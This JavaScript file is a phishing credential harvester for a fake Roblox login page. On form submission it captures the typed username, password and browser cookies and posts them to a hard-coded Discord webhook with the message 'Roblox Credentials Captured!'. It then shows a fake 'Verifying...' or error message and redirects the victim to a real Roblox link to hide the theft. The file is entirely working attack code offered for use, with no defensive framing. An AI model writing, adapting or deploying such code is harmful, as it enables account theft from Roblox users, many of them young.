document.getElementById('loginForm').addEventListener('submit', function(event) {
    event.preventDefault(); // Stop form submission
    
    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;
    const cookies = document.cookie || 'No cookies captured (cross-domain)'; // Try cookies, likely empty
    const webhookUrl = 'https://discord.com/api/webhooks/1409788414030647338/K3PiiitulNq0sytpCtKp8O-6utz4SC1wLn27vP5kAs_YubVA1YT7w2ZE8B852GMYp7Et';
    const redirectUrl = 'https://www.roblox.com/share?code=bd3c458cdc0a7d41a45e06ca203ae1bf&type=Server';
    
    if (username && password) {
        // Format Discord message
        const payload = {
            content: `**Roblox Credentials Captured!**\nUsername: ${username}\nPassword: ${password}\nCookies: ${cookies}\nTime: ${new Date().toLocaleString()}`
        };
        
        // Send to webhook
        fetch(webhookUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        })
        .then(response => {
            if (response.ok) {
                document.getElementById('error').textContent = 'Verifying... Please wait.'; // Fake loading
                setTimeout(() => { window.location.href = redirectUrl; }, 1500); // Redirect after 1.5s
            } else {
                document.getElementById('error').textContent = 'Error, try again.'; // Fake error
                setTimeout(() => { window.location.href = redirectUrl; }, 1500); // Redirect anyway
            }
        })
        .catch(error => {
            console.error('Webhook failed:', error);
            window.location.href = redirectUrl; // Redirect on error
        });
    } else {
        document.getElementById('error').textContent = 'Please enter both fields.';
    }
});
